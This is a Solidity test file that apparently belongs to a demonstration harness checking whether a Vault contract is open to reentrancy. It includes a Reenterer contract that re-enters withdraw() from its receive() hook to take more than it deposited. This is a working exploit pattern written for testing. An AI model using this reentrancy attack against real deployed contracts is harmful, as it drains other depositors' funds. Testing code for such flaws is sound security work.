// SPDX-License-Identifier: MIT
// Project Sentinel demonstration test. The same file runs against the vulnerable and the safe variant.
// test_preconditions must pass in both. test_claim passes only if the weakness is shown.
pragma solidity 0.8.30;

import {Vault} from "../src/Vault.sol";

contract Reenterer {
    Vault private immutable vault;
    bool private entered;

    constructor(Vault vault_) {
        vault = vault_;
    }

    function start() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (!entered) {
            entered = true;
            vault.withdraw();
        }
    }
}

contract Depositor {
    function deposit(Vault vault) external payable {
        vault.deposit{value: msg.value}();
    }
}

contract ClaimTest {
    receive() external payable {}

    function funded() private returns (Vault vault) {
        vault = new Vault();
        Depositor other = new Depositor();
        other.deposit{value: 5 ether}(vault);
    }

    function test_preconditions() public {
        Vault vault = funded();
        vault.deposit{value: 1 ether}();
        uint256 balanceBefore = address(this).balance;
        vault.withdraw();
        require(address(this).balance == balanceBefore + 1 ether, "an honest withdrawal returns the deposit");
        require(address(vault).balance == 5 ether, "the other deposit stays in the vault");
    }

    function test_claim() public {
        Vault vault = funded();
        Reenterer reenterer = new Reenterer(vault);
        try reenterer.start{value: 1 ether}() {} catch {}
        require(address(reenterer).balance > 1 ether, "SENTINEL_CLAIM_NOT_SHOWN");
    }
}
